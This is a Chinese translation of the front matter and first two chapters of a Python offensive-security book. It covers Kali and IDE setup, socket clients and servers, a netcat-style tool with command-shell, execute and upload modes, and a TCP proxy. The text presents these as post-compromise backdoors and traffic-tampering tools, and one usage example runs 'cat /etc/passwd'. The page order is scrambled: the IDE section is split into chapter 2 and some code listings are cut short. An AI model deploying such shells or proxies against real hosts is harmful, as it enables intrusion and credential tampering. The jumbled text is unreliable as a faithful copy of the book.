# 黑帽 Python 第二版：黑客与渗透测试者的 Python 编程






# 致 Pat

虽然我们从未谋面，但我永远感激你赐予我的每一位美好家庭成员。

加拿大癌症协会
www.cancer.ca

# 关于作者

Justin Seitz 是 Immunity, Inc. 的高级安全研究员，他将时间花在漏洞挖掘、逆向工程、编写漏洞利用代码和编写 Python 上。他是 *Gray Hat Python* 的作者，这是第一本涵盖 Python 在安全分析中应用的书籍。

# 关于技术审阅

Dan Frisch 拥有超过十年的信息安全经验。目前，他是加拿大执法机构的高级安全分析师。在此之前，他曾担任顾问，为北美金融和科技公司提供安全评估。由于他对技术的痴迷并拥有三段黑带，你可以（正确地）假设他的整个生活都围绕着 *The Matrix*。

自从 Commodore PET 和 VIC-20 的早期时代以来，技术一直是 Cliff Janzen 的常伴（有时甚至是痴迷！）。Cliff 在从事 IT 运营十年后，于 2008 年转向信息安全领域，发现了他的职业热情。在过去的几年里，Cliff 一直愉快地担任安全顾问，从事从策略审查到渗透测试的各种工作，他很幸运能拥有一份也是他最爱的爱好的职业。


## 4 使用Scapy掌控网络

- 窃取电子邮件凭证

# 9
探索互联网的乐趣

- 浏览器中间人（某种程度上）

## 前言

Python 仍然是信息安全领域的主导语言，尽管关于编程语言选择的讨论有时看起来更像一场宗教战争。基于 Python 的工具涵盖了各种模糊测试器、代理，甚至偶尔出现的漏洞利用工具。像 CANVAS 这样的漏洞利用框架是用 Python 编写的，像 PyEmu 或 Sulley 这样较为冷门的工具也是如此。

我编写的几乎所有模糊测试器或漏洞利用工具都是用 Python 完成的。事实上，Chris Valasek 和我最近进行的汽车黑客研究中，就包含一个使用 Python 向汽车网络注入 CAN 消息的库！

如果你有兴趣钻研信息安全任务，Python 是一门极佳的语言，因为它拥有大量可供使用的逆向工程和漏洞利用库。现在，只要 Metasploit 的开发者们能清醒过来，从 Ruby 转向 Python，我们的社区就会团结一致。

在这本新书中，Justin 涵盖了一个有抱负的年轻黑客起步所需的广泛主题。他详细讲解了如何读写网络数据包、如何嗅探网络，以及进行 Web 应用程序审计和攻击可能需要的一切。然后，他花了大量时间深入探讨如何编写代码来处理攻击 Windows 系统的具体问题。总的来说，《黑帽 Python》是一本有趣的读物，虽然它可能不会让你变成像我这样的超级特技黑客，但它肯定能让你踏上这条路。记住，脚本小子和专业人士之间的区别，就在于仅仅使用别人的工具和编写自己的工具之间的区别。

查理·米勒
密苏里州圣路易斯
2014年9月

## 前言

Python 黑客。这两个词确实可以用来描述我。在 Immunity，我很幸运能与那些真正懂得如何编写 Python 代码的人一起工作。我不是那种人。我花了大量时间进行渗透测试，这需要快速开发 Python 工具，重点在于执行和交付结果（不一定追求美观、优化，甚至稳定性）。在整本书中，你将了解到这就是我的编码方式，但我也觉得这是我成为一名强大渗透测试人员的部分原因。我希望这种理念和风格也能对你有所帮助。

随着你阅读本书的深入，你也会意识到我并没有对任何单一主题进行深入探讨。这是有意为之。我想给你最基础的内容，带一点特色，让你拥有一些基础知识。考虑到这一点，我在书中穿插了一些想法和作业，以激发你自己的方向。我鼓励你探索这些想法，我很乐意听到你自己的实现、工具或完成的作业。

与任何技术书籍一样，不同技能水平的读者（无论是 Python 还是信息安全领域）对本书的体验会有所不同。有些人可能只是随手翻翻，挑选与当前咨询项目相关的章节，而另一些人可能会从头到尾通读。我建议，如果你是 Python 初级到中级程序员，最好从书的开头开始，按顺序通读。你将在此过程中学到一些很好的基础模块。

首先，我在第 2 章介绍了一些网络基础知识，然后在第 3 章逐步讲解原始套接字，在第 4 章使用 Scapy 进行一些更有趣的网络工具开发。本书的下一部分涉及 Web 应用程序黑客技术，从第 5 章的自定义工具开始，然后在第 6 章扩展流行的 Burp Suite。从那里，我们将花大量时间讨论木马，从第 7 章的 GitHub 命令与控制开始，一直到第 10 章，我们将介绍一些 Windows 权限提升技巧。最后一章是关于使用 Volatility 自动化一些攻击性内存取证技术。

我尽量保持代码示例简短扼要，解释也同样如此。如果你对 Python 相对陌生，我鼓励你敲出每一行代码，以培养编码的肌肉记忆。本书的所有源代码示例均可在 http://nostarch.com/blackhatpython/ 获取。

我们开始吧！

## 致谢

我要感谢我的家人——我美丽的妻子克莱尔，以及我的五个孩子艾米丽、卡特、科恩、布雷迪和梅森——感谢他们在这一年半我写书期间给予的所有鼓励和包容。我的兄弟、姐妹、妈妈、爸爸和波莱特也给了我很多动力，让我无论遇到什么困难都能坚持下去。我爱你们所有人。

感谢 Immunity 的所有同事（如果空间允许，我会在这里列出你们每个人的名字）：感谢你们日复一日地容忍我。你们真是一群了不起的伙伴。感谢 No Starch 团队——泰勒、比尔、塞雷娜和莉——感谢你们为这本书以及你们系列中的其他书籍所付出的所有辛勤工作。我们都非常感激。

我还要感谢我的技术审稿人丹·弗里施和克利夫·詹森。这两位逐行输入并批评了每一行代码，编写了支持代码，进行了编辑，并在整个过程中提供了绝对出色的支持。任何写信息安全书籍的人都应该让这两位加入；他们非常出色，甚至超乎想象。

感谢其他与我分享饮料、欢笑和 GChats 的伙伴们：感谢你们让我向你们抱怨写这本书的烦恼。

# 1
## 设置你的 Python 环境

这是本书最不有趣——但至关重要——的部分，我们将逐步介绍如何设置一个编写和测试 Python 的环境。我们将进行一个速成课程，设置一个 Kali Linux 虚拟机（VM）并安装一个不错的 IDE，以便你拥有开发代码所需的一切。在本章结束时，你应该准备好处理本书其余部分的练习和代码示例。

在开始之前，请先下载并安装 VMWare Player。¹ 我还建议你准备好一些 Windows 虚拟机，包括 Windows XP 和 Windows 7，最好都是 32 位版本。

1. 你可以从 http://www.vmware.com/ 下载 VMWare Player。

### 安装 Kali Linux

Kali 是 BackTrack Linux 发行版的后继者，由 Offensive Security 从头开始设计为一个渗透测试操作系统。它预装了许多工具，并且基于 Debian Linux，因此你还可以安装操作系统初始之外的各种额外工具和库。

首先，从以下 URL 获取 Kali 虚拟机镜像：http://images.offensive-security.com/kali-linux-1.0.9-vm-i486.7z。下载并解压镜像，然后双击它以启动 VMWare Player。默认用户名是 *root*，密码是 *toor*。这应该能让你进入完整的 Kali 桌面环境，如图 1-1 所示。

![](img/caf3a3e41b8be56370380ed47da722a5_23_0.png)

图 1-1：Kali Linux 桌面

我们要做的第一件事是确保安装了正确版本的 Python。本书将全程使用 Python 2.7。在 shell（**应用程序 ▸ 附件 ▸ 终端**）中，执行以下命令：

```
root@kali:~# python --version
Python 2.7.3
root@kali:~#
```

2. 要获取本章中链接的“可点击”列表，请访问 http://nostarch.com/blackhatpython/。

如果你下载了我上面推荐的确切镜像，Python 2.7 将自动安装。请注意，使用不同版本的 Python 可能会破坏本书中的一些代码示例。特此警告。

现在让我们添加一些有用的 Python 包管理工具，即 easy_install 和 pip。它们类似于 apt 包管理器，因为它们允许你直接安装 Python 库，而无需手动下载、解压和安装。让我们通过发出以下命令来安装这两个包管理器：

```
root@kali:~#: apt-get install python-setuptools python-pip
```

当包安装完成后，我们可以进行快速测试，并安装我们将在第 7 章中用于构建基于 GitHub 的木马的模块。在终端中输入以下内容：

```
root@kali:~#: pip install github3.py
```

你应该会在终端中看到输出，表明库正在下载和安装。
然后进入 Python shell 并验证它是否正确安装：

```
root@kali:~#: python
Python 2.7.3 (default, Mar 14 2014, 11:57:14)
[GCC 4.7.2] on linux2
Type "help", "copyright", "credits" or "license" for more information.
>>> import github3
>>> exit()
```

如果你的结果与这些不完全相同，那么你的 Python 环境存在“配置错误”，你给我们 Python 道场带来了巨大的耻辱！在这种情况下，请确保你遵循了上述所有步骤，并且拥有正确版本的 Kali。

请记住，对于本书中的大多数示例，你可以在各种环境中开发代码，包括 Mac、Linux 和 Windows。有些章节是特定于 Windows 的，我会在章节开头确保让你知道。

现在我们已经设置好了黑客虚拟机，让我们安装一个用于开发的 Python IDE。

### WingIDE

虽然我通常不提倡使用商业软件产品，但 WingIDE 是我在 Immunity 过去七年中使用过的最佳 IDE。WingIDE 提供了所有基本的 IDE 功能，如自动完成和函数参数解释，但其调试功能才是它

# 2

## 网络：基础

网络过去是、将来也永远是黑客最性感的舞台。攻击者仅凭简单的网络访问权限就能做几乎所有事情，例如扫描主机、注入数据包、嗅探数据、远程利用主机等等。但如果你是一名已经深入企业目标内部的攻击者，你可能会发现自己陷入了一点困境：你没有任何工具来执行网络攻击。没有 netcat。没有 Wireshark。没有编译器，也没有办法安装一个。然而，你可能会惊讶地发现，在很多情况下，你会发现一个 Python 安装，因此我们将从这里开始。

本章将为你介绍一些使用 socket¹ 模块进行 Python 网络编程的基础知识。在此过程中，我们将构建客户端、服务器和一个 TCP 代理；然后将它们变成我们自己的 netcat，配备命令 shell。

1. 完整的 socket 文档可以在这里找到：http://docs.python.org/2/library/socket.html。

本章是后续章节的基础，我们将在后续章节中构建主机发现工具、实现跨平台嗅探器，并创建一个远程木马框架。让我们开始吧。

### 一段话概括 Python 网络编程

程序员有许多第三方工具可以在 Python 中创建网络服务器和客户端，但所有这些工具的核心模块是 socket。该模块提供了快速编写 TCP 和 UDP 客户端与服务器、使用原始套接字等所需的所有必要组件。对于入侵或维持对目标机器的访问而言，这个模块就是你真正需要的一切。让我们从创建一些简单的客户端和服务器开始，这是你将编写的两种最常见的快速网络脚本。

### TCP 客户端

在渗透测试中，我曾无数次需要快速编写一个 TCP 客户端来测试服务、发送垃圾数据、进行模糊测试或执行其他众多任务。如果你在大型企业环境中工作，你将无法使用网络工具或编译器，有时你甚至会缺少最基础的功能，比如复制/粘贴或互联网连接。这时，能够快速创建 TCP 客户端就显得极其方便。但闲话少说——让我们开始编码吧。这是一个简单的 TCP 客户端。

```python
import socket

target_host = "www.google.com"
target_port = 80

# create a socket object
client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

# connect the client
client.connect((target_host,target_port))

# send some data
client.send("GET / HTTP/1.1\r\nHost: google.com\r\n\r\n")

# receive some data
response = client.recv(4096)

print response
```

我们首先使用 AF_INET 和 SOCK_STREAM 参数创建一个 socket 对象 ❶。AF_INET 参数表示我们将使用标准的 IPv4 地址或主机名，SOCK_STREAM 表明这将是一个 TCP 客户端。然后我们将客户端连接到服务器 ② 并发送一些数据 ③。最后一步是接收一些数据并打印出响应 ④。这是最简单的 TCP 客户端形式，但也是你最常编写的形式。

在上面的代码片段中，我们对套接字做了一些你肯定需要了解的重要假设。第一个假设是我们的连接总会成功，第二个假设是服务器总是期望我们先发送数据（而不是期望先向你发送数据并等待你的响应）。我们的第三个假设是服务器总会及时地向我们发送数据。我们做出这些假设主要是为了简单起见。虽然程序员对于如何处理阻塞套接字、套接字异常处理等有不同看法，但渗透测试人员很少会将这些精细的功能构建到用于侦察或利用工作的快速粗糙工具中，因此我们将在本章中省略它们。

### UDP 客户端

Python UDP 客户端与 TCP 客户端没有太大区别；我们只需要做两个小改动就能让它以 UDP 形式发送数据包。

```python
import socket

target_host = "127.0.0.1"
target_port = 80

# create a socket object
client = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

# send some data
client.sendto("AAABBBCCC",(target_host,target_port))

# receive some data
data, addr = client.recvfrom(4096)

print data
```

如你所见，我们在创建 socket 对象时将套接字类型更改为 SOCK_DGRAM ①。下一步是简单地调用 sendto() ②，传入数据和你想要发送数据到的服务器。因为 UDP 是无连接协议，所以不需要事先调用 connect()。最后一步是调用 recvfrom() ③ 来接收 UDP 数据。你还会注意到它返回了数据以及远程主机和端口的详细信息。

同样，我们不追求成为卓越的网络程序员；我们希望快速、简单且足够可靠，以处理我们日常的黑客任务。让我们继续创建一些简单的服务器。

除了其他 IDE。我将快速介绍一下 WingIDE 的商业版本，但当然你应该选择最适合你的版本。³

你可以从 http://www.wingware.com/ 获取 WingIDE，我建议你安装试用版，以便亲身体验商业版本中的一些功能。

你可以在任何你希望的平台上进行开发，但最好至少在开始时将 WingIDE 安装在你的 Kali 虚拟机上。如果你一直按照我的说明操作，请确保下载 WingIDE 的 32 位 .deb 包，并将其保存到你的用户目录。然后进入终端并运行以下命令：

```
root@kali:~# dpkg -i wingide5_5.0.9-1_i386.deb
```

这应该会按计划安装 WingIDE。如果你遇到任何安装错误，可能是依赖项未满足。在这种情况下，只需运行：

```
root@kali:~# apt-get -f install
```

这应该会修复任何缺失的依赖项并安装 WingIDE。要验证你是否已正确安装，请确保你可以如图 1-2 所示访问它。

![](img/caf3a3e41b8be56370380ed47da722a5_25_0.png)

3. 要比较各版本的功能，请访问 https://wingware.com/wingide/features/。

启动 WingIDE 并打开一个新的空白 Python 文件。然后按照我的快速介绍，了解一些有用的功能。首先，你的屏幕应该如图 1-3 所示，左上角是你的主要代码编辑区域，底部有一组选项卡。

![](img/caf3a3e41b8be56370380ed47da722a5_26_0.png)

图 1-3：WingIDE 主窗口布局

让我们编写一些简单的代码来演示 WingIDE 的一些有用功能，包括调试探针和堆栈数据选项卡。在编辑器中输入以下代码：

```python
def sum(number_one,number_two):
    number_one_int = convert_integer(number_one)
    number_two_int = convert_integer(number_two)

    result = number_one_int + number_two_int

    return result

def convert_integer(number_string):

    converted_integer = int(number_string)
    return converted_integer

answer = sum("1","2")
```

这是一个非常刻意的例子，但它很好地演示了如何使用 WingIDE 让你的生活更轻松。用任何你想要的文件名保存它，点击 **Debug** 菜单项，然后选择 **Select Current as Main Debug File** 选项，如图 1-4 所示。

![](img/caf3a3e41b8be56370380ed47da722a5_27_0.png)

图 1-4：设置当前 Python 脚本进行调试

现在在以下代码行设置断点：

```python
return converted_integer
```

你可以通过点击左侧边距或按 F9 键来完成。你应该会在边距中看到一个小红点出现。现在按 F5 运行脚本，执行应该会在你的断点处停止。点击 **Stack Data** 选项卡，你应该会看到如图 1-5 所示的屏幕。

堆栈数据选项卡将向我们展示一些有用的信息，例如在我们的断点被触发时任何局部和全局变量的状态。这允许你调试更高级的代码，在这些代码中你需要在执行期间检查变量以追踪错误。如果你点击下拉栏，你还可以看到当前的调用堆栈，它告诉你哪个函数调用了你当前所在的函数。查看图 1-6 以了解堆栈跟踪。

![](img/caf3a3e41b8be56370380ed47da722a5_28_0.png)

图 1-5：断点命中后查看堆栈数据

![](img/caf3a3e41b8be56370380ed47da722a5_28_1.png)

图 1-6：查看当前堆栈跟踪

我们可以看到 convert_integer 是从我们 Python 脚本第 3 行的 sum 函数中调用的。如果你有递归函数调用或一个函数从多个可能的地方被调用，这将变得非常有用。使用堆栈数据选项卡在你的 Python 开发生涯中将非常方便！

下一个主要功能是调试探针选项卡。此选项卡使你能够进入一个 Python shell，该 shell 在你的断点被触发的确切时刻的当前上下文中执行。这让你可以检查和修改变量，以及编写小的测试代码片段来尝试新想法或进行故障排除。图 1-7 演示了如何检查 converted_integer 变量并更改其值。

![](img/caf3a3e41b8be56370380ed47da722a5_29_0.png)

在你进行一些修改后，你可以通过按 F5 来恢复脚本的执行。

尽管这是一个非常简单的例子，但它演示了 WingIDE 在开发和调试 Python 脚本方面一些最有用的功能。⁴

这就是我们开始为本书其余部分开发代码所需要的一切。别忘了为 Windows 特定章节准备虚拟机作为目标机器，但当然使用原生硬件应该不会有任何问题。

现在让我们进入一些真正的乐趣吧！

> 4. 如果你已经在使用一个具有与 WingIDE 相当功能的 IDE，请给我发邮件或推特，因为我很想听听！

### TCP 服务器

在 Python 中创建 TCP 服务器与创建客户端一样简单。当你编写命令行 shell 或构建代理时（我们稍后都会实现），你可能需要使用自己的 TCP 服务器。让我们从创建一个标准的多线程 TCP 服务器开始。敲出下面的代码：

```python
import socket
import threading

bind_ip   = "0.0.0.0"
bind_port = 9999

server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

❶ server.bind((bind_ip, bind_port))

❷ server.listen(5)

print "[*] Listening on %s:%d" % (bind_ip, bind_port)

# this is our client-handling thread
❸ def handle_client(client_socket):

    # print out what the client sends
    request = client_socket.recv(1024)

    print "[*] Received: %s" % request

    # send back a packet
    client_socket.send("ACK!")

    client_socket.close()

while True:

    ❹ client, addr = server.accept()

    print "[*] Accepted connection from: %s:%d" % (addr[0], addr[1])

    # spin up our client thread to handle incoming data
    client_handler = threading.Thread(target=handle_client, args=(client,))
    ❺ client_handler.start()
```

首先，我们传入服务器要监听的 IP 地址和端口 ❶。接着，我们告诉服务器开始监听 ❷，并将最大连接积压数设置为 5。然后，我们让服务器进入主循环，等待传入的连接。当客户端连接时 ❹，我们将客户端套接字接收到 `client` 变量中，将远程连接详细信息接收到 `addr` 变量中。然后，我们创建一个新的线程对象，该对象指向我们的 `handle_client` 函数，并将客户端套接字对象作为参数传递给它。接着，我们启动线程来处理客户端连接 ❺，而我们的主服务器循环则准备好处理下一个传入的连接。`handle_client` ❻ 函数执行 `recv()` 操作，然后向客户端发送一条简单的消息。

如果你使用我们之前构建的 TCP 客户端，你可以向服务器发送一些测试数据包，你应该会看到如下输出：

```
[*] Listening on 0.0.0.0:9999
[*] Accepted connection from: 127.0.0.1:62512
[*] Received: ABCDEF
```

就是这样！非常简单，但这是一段非常有用的代码，我们将在接下来的几节中扩展它，用于构建一个 netcat 替代品和一个 TCP 代理。

### 替代 Netcat

Netcat 是网络工具中的瑞士军刀，因此精明的系统管理员会将其从系统中移除也就不足为奇了。我遇到过不止一次，服务器没有安装 netcat，但安装了 Python。在这些情况下，创建一个简单的网络客户端和服务器非常有用，你可以用它来推送文件，或者设置一个监听器来提供命令行访问权限。如果你通过 Web 应用程序入侵了系统，那么绝对值得植入一个 Python 回调，以便在不首先消耗你的木马或后门的情况下提供二次访问权限。创建这样的工具也是一个很好的 Python 练习，所以让我们开始吧。

```python
import sys
import socket
import getopt
import threading
import subprocess

# define some global variables
listen             = False
command            = False
upload             = False
execute            = ""
target             = ""
upload_destination = ""
port               = 0
```

在这里，我们只是导入所有必要的库并设置一些全局变量。还没有进行繁重的工作。

现在让我们创建主函数，负责处理命令行参数并调用其余函数。

```python
def usage():
    print "BHP Net Tool"
    print
    print "Usage: bhpnet.py -t target_host -p port"
    print "-l --listen             - listen on [host]:[port] for incoming connections"
    print "-e --execute=file_to_run - execute the given file upon receiving a connection"
    print "-c --command            - initialize a command shell"
    print "-u --upload=destination  - upon receiving connection upload a file and write to [destination]"
    print
    print
    print "Examples: "
    print "bhpnet.py -t 192.168.0.1 -p 5555 -l -c"
    print "bhpnet.py -t 192.168.0.1 -p 5555 -l -u=c:\target.exe"
    print "bhpnet.py -t 192.168.0.1 -p 5555 -l -e=\"cat /etc/passwd\""
    print "echo 'ABCDEFGHI' | ./bhpnet.py -t 192.168.11.12 -p 135"
    sys.exit(0)

def main():
    global listen
    global port
    global execute
    global command
    global upload_destination
    global target

    if not len(sys.argv[1:]):
        usage()

    # read the commandline options
    try:
        opts, args = getopt.getopt(sys.argv[1:],"hle:t:p:cu:", ["help","listen","execute","target","port","command","upload"])
    except getopt.GetoptError as err:
        print str(err)
        usage()

    for o, a in opts:
        if o in ("-h", "--help"):
            usage()
        elif o in ("-l", "--listen"):
            listen = True
        elif o in ("-e", "--execute"):
            execute = a
        elif o in ("-c", "--commandshell"):
            command = True
        elif o in ("-u", "--upload"):
            upload_destination = a
        elif o in ("-t", "--target"):
            target = a
        elif o in ("-p", "--port"):
            port = int(a)
        else:
            assert False, "Unhandled Option"

    # are we going to listen or just send data from stdin?
    if not listen and len(target) and port > 0:

        # read in the buffer from the commandline
        # this will block, so send CTRL-D if not sending input
        # to stdin
        buffer = sys.stdin.read()

        # send data off
        client_sender(buffer)

    # we are going to listen and potentially
    # upload things, execute commands, and drop a shell back
    # depending on our command line options above
    if listen:
        server_loop()

main()
```

我们首先读取所有命令行选项 ❷，并根据检测到的选项设置必要的变量。如果任何命令行参数不符合我们的标准，我们会打印出有用的用法信息 ❶。在下一段代码 ❸ 中，我们试图模拟 netcat 从标准输入读取数据并将其通过网络发送。如前所述，如果你计划交互式发送数据，你需要发送 CTRL-D 来绕过标准输入读取。最后一部分 ❹ 是我们检测到要设置监听套接字并处理进一步命令（上传文件、执行命令、启动命令 shell）的地方。

现在让我们开始为这些功能搭建基础，从客户端代码开始。在 `main` 函数上方添加以下代码。

```python
def client_sender(buffer):

    client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

    try:
        # connect to our target host
        client.connect((target, port))

        if len(buffer):
            client.send(buffer)

        while True:
            # now wait for data back
            recv_len = 1
            response = ""

            while recv_len:
                data = client.recv(4096)
                recv_len = len(data)
                response += data

                if recv_len < 4096:
                    break

            print response,

            # wait for more input
            buffer = raw_input("")
            buffer += "\n"

            # send it off
            client.send(buffer)

    except:
        print "[*] Exception! Exiting."

        # tear down the connection
        client.close()
```

现在，这段代码的大部分对你来说应该很熟悉了。我们首先设置 TCP 套接字对象，然后测试 ❶ 是否从标准输入接收到任何输入。如果一切正常，我们将数据发送到远程目标，并接收返回的数据 ❷，直到没有更多数据可接收。然后我们等待用户进一步输入 ❸，并继续发送和接收数据，直到用户终止脚本。额外的换行符专门附加到我们的用户输入中，以便我们的客户端能够与我们的命令 shell 兼容。现在我们将继续创建主服务器循环和一个存根函数，该函数将处理我们的命令执行和完整的命令 shell。

```python
def server_loop():
    global target

    # if no target is defined, we listen on all interfaces
    if not len(target):
        target = "0.0.0.0"

    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.bind((target, port))
```

### 初步测试

现在让我们稍微操作一下，看看输出结果。在一个终端或 cmd.exe 命令行窗口中，像这样运行我们的脚本：

```
justin$ ./bhnet.py -l -p 9999 -c
```

现在你可以打开另一个终端或 cmd.exe，以客户端模式运行我们的脚本。请记住，我们的脚本会从标准输入读取数据，并持续读取直到收到 EOF（文件结束）标记。要发送 EOF，请在键盘上按 CTRL-D：

```
justin$ ./bhnet.py -t localhost -p 9999
<CTRL-D>
<BHP:#>  ls -la
total 32
drwxr-xr-x  4 justin  staff   136 18 Dec 19:45 .
drwxr-xr-x  4 justin  staff   136  9 Dec 18:09 ..
-rwxrwxrwt  1 justin  staff  8498 19 Dec 06:38 bhnet.py
-rw-r--r--  1 justin  staff   844 10 Dec 09:34 listing-1-3.py
<BHP:#>  pwd
/Users/justin/svn/BHP/code/Chapter2
<BHP:#>
```

你可以看到我们收到了自定义的命令行 shell，而且因为我们是在 Unix 主机上，所以可以运行一些本地命令并接收输出，就像通过 SSH 登录或直接在机器上操作一样。我们也可以用客户端以传统老式的方式发送请求：

```
justin$ echo -ne "GET / HTTP/1.1\r\nHost: www.google.com\r\n\r\n" | ./bhnet.py -t www.google.com -p 80

HTTP/1.1 302 Found
Location: http://www.google.ca/
Cache-Control: private
Content-Type: text/html; charset=UTF-8
P3P: CP="This is not a P3P policy! See http://www.google.com/support/accounts/bin/answer.py?hl=en&answer=151657 for more info."
Date: Wed, 19 Dec 2012 13:22:55 GMT
Server: gws
Content-Length: 218
X-XSS-Protection: 1; mode=block
X-Frame-Options: SAMEORIGIN

<HTML><HEAD><meta http-equiv="content-type" content="text/html;charset=utf-8">
<TITLE>302 Moved</TITLE></HEAD><BODY>
<H1>302 Moved</H1>
The document has moved
<A HREF="http://www.google.ca/">here</A>.
</BODY></HTML>
[*] Exception! Exiting.

justin$
```

就是这样！这不是什么超级高深的技术，但它为你如何在 Python 中快速搭建客户端和服务器套接字并将其用于恶意目的打下了良好基础。当然，最重要的是基础：发挥你的想象力去扩展或改进它。接下来，让我们构建一个 TCP 代理，这在众多攻击场景中都非常有用。

### 构建 TCP 代理

在你的工具包中拥有一个 TCP 代理有很多理由，无论是为了转发流量以在主机间跳转，还是在评估基于网络的软件时。在企业环境中执行渗透测试时，你经常会面临这样的情况：无法运行 Wireshark，无法在 Windows 上加载驱动程序来嗅探本地回环，或者网络分段阻止你直接对目标主机运行工具。我在许多情况下都使用过一个简单的 Python 代理来帮助理解未知协议、修改发送到应用程序的流量，以及为模糊测试器创建测试用例。让我们开始吧。

```python
import sys
import socket
import threading

def server_loop(local_host, local_port, remote_host, remote_port, receive_first):
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        server.bind((local_host, local_port))
    except:
        print "[!!] Failed to listen on %s:%d" % (local_host, local_port)
        print "[!!] Check for other listening sockets or correct permissions."
        sys.exit(0)

    print "[*] Listening on %s:%d" % (local_host, local_port)
    server.listen(5)

    while True:
        client_socket, addr = server.accept()
        # print out the local connection information
        print "[==>] Received incoming connection from %s:%d" % (addr[0], addr[1])
        # start a thread to talk to the remote host
        proxy_thread = threading.Thread(target=proxy_handler, args=(client_socket, remote_host, remote_port, receive_first))
        proxy_thread.start()

def main():
    # no fancy command-line parsing here
    if len(sys.argv[1:]) != 5:
        print "Usage: ./proxy.py [localhost] [localport] [remotehost] [remoteport] [receive_first]"
        print "Example: ./proxy.py 127.0.0.1 9000 10.12.132.1 9000 True"
        sys.exit(0)

    # setup local listening parameters
    local_host = sys.argv[1]
    local_port = int(sys.argv[2])

    # setup remote target
    remote_host = sys.argv[3]
    remote_port = int(sys.argv[4])

    # this tells our proxy to connect and receive data
    # before sending to the remote host
    receive_first = sys.argv[5]

    if "True" in receive_first:
        receive_first = True
    else:
        receive_first = False

    # now spin up our listening socket
    server_loop(local_host, local_port, remote_host, remote_port, receive_first)

main()
```

大部分内容应该看起来很熟悉：我们接收一些命令行参数，然后启动一个服务器循环来监听连接。当

### 代理处理函数

当一个新的连接请求进来时，我们将其交给我们的 `proxy_handler`，它负责处理数据流两侧的所有发送和接收工作。

现在，让我们通过在主函数上方添加以下代码来深入研究 `proxy_handler` 函数。

```python
def proxy_handler(client_socket, remote_host, remote_port, receive_first):

    # 连接到远程主机
    remote_socket = socket.socket(socket.AF_INET,
                                  socket.SOCK_STREAM)
    remote_socket.connect((remote_host, remote_port))

    # 如果需要，从远程端接收数据
    if receive_first:
        remote_buffer = receive_from(remote_socket)
        hexdump(remote_buffer)

        # 将其发送给我们的响应处理器
        remote_buffer = response_handler(remote_buffer)

        # 如果我们有数据要发送给本地客户端，就发送它
        if len(remote_buffer):
            print "[<==] Sending %d bytes to localhost." % len(remote_buffer)
            client_socket.send(remote_buffer)

    # 现在让我们循环读取本地数据，
    # 发送到远程，再发送回本地
    # 重复此过程
    while True:

        # 从本地主机读取
        local_buffer = receive_from(client_socket)

        if len(local_buffer):
            print "[==>] Received %d bytes from localhost." % len(local_buffer)
            hexdump(local_buffer)

            # 将其发送给我们的请求处理器
            local_buffer = request_handler(local_buffer)

            # 将数据发送到远程主机
            remote_socket.send(local_buffer)
            print "[==>] Sent to remote."

        # 接收远程响应
        remote_buffer = receive_from(remote_socket)

        if len(remote_buffer):
            print "[<==] Received %d bytes from remote." % len(remote_buffer)
            hexdump(remote_buffer)

            # 发送给我们的响应处理器
            remote_buffer = response_handler(remote_buffer)

            # 将响应发送到本地套接字
            client_socket.send(remote_buffer)

            print "[<==] Sent to localhost."

        # 如果任一侧没有更多数据，则关闭连接
        if not len(local_buffer) or not len(remote_buffer):
            client_socket.close()
            remote_socket.close()
            print "[*] No more data. Closing connections."

            break
```

这个函数包含了我们代理的大部分逻辑。首先，我们检查是否需要先向远程端发起连接并请求数据，然后再进入主循环 ❶。一些服务器守护进程会期望你先这样做（例如，FTP服务器通常会先发送一个横幅）。然后我们使用 `receive_from` 函数 ❷，该函数在通信的两侧都被重用；它简单地接收一个已连接的套接字对象并执行接收操作。接着我们转储数据包的内容 ❸，以便检查是否有任何有趣的信息。接下来，我们将输出交给 `response_handler` 函数 ❹。在这个函数内部，你可以修改数据包内容、执行模糊测试任务、测试身份验证问题，或者任何你想要做的事情。还有一个配套的 `request_handler` 函数，用于修改出站流量。最后一步是将接收到的缓冲区发送给我们的本地客户端。代理代码的其余部分很直接：我们持续从本地读取、处理、发送到远程、从远程读取、处理，然后发送回本地，直到检测不到更多数据为止 ❺。

让我们把其余的函数组合起来以完成我们的代理。

```python
# 这是一个非常漂亮的十六进制转储函数，直接取自
# 这里的评论：
# http://code.activestate.com/recipes/142812-hex-dumper/
def hexdump(src, length=16):
    result = []
    digits = 4 if isinstance(src, unicode) else 2
    for i in xrange(0, len(src), length):
        s = src[i:i+length]
        hexa = b' '.join(["%0*X" % (digits, ord(x))  for x in s])
        text = b''.join([x if 0x20 <= ord(x) < 0x7F else b'.'  for x in s])
        result.append( b"%04X   %-*s   %s" % (i, length*(digits + 1), hexa, text) )
    print b'\n'.join(result)
```

```python
❷ def receive_from(connection):
    buffer = ""

    # 我们设置一个2秒的超时；根据你的
    # 目标，这可能需要调整
    connection.settimeout(2)

    try:
        # 持续读取到缓冲区，直到
        # 没有更多数据
        # 或者我们超时
        while True:
            data = connection.recv(4096)
            if not data:
                break
            buffer += data
    except:
        pass

    return buffer
```

```python
# 修改任何发往远程主机的请求
❸ def request_handler(buffer):
    # 执行数据包修改
    return buffer
```

```python
❹ # 修改任何发往本地主机的响应
def response_handler(buffer):
    # 执行数据包修改
    return buffer
```

这是完成我们代理的最后一部分代码。首先，我们创建十六进制转储函数 ❶，它将简单地输出数据包的详细信息，包括其十六进制值和ASCII可打印字符。这对于理解未知协议、在明文协议中查找用户凭证等非常有用。`receive_from` 函数 ❷ 用于接收本地和远程数据，我们只需传入要使用的套接字对象。默认情况下，设置了两秒的超时，如果你代理的流量是到其他国家或通过有损网络，这可能过于激进（根据需要增加超时）。函数的其余部分只是处理接收数据，直到在连接的另一端检测到更多数据。我们最后两个函数 ❸ ❹ 使你能够修改发往代理任一端的任何流量。这很有用，例如，当明文用户凭证被发送时，你想尝试通过传递 `admin` 而不是 `justin` 来提升应用程序的权限。现在我们已经设置好了代理，让我们来测试一下。

### 测试代理

现在我们有了核心代理循环和支持函数，让我们针对一个FTP服务器进行测试。使用以下选项启动代理：

```
justin$ sudo ./proxy.py 127.0.0.1 21 ftp.target.ca 21 True
```

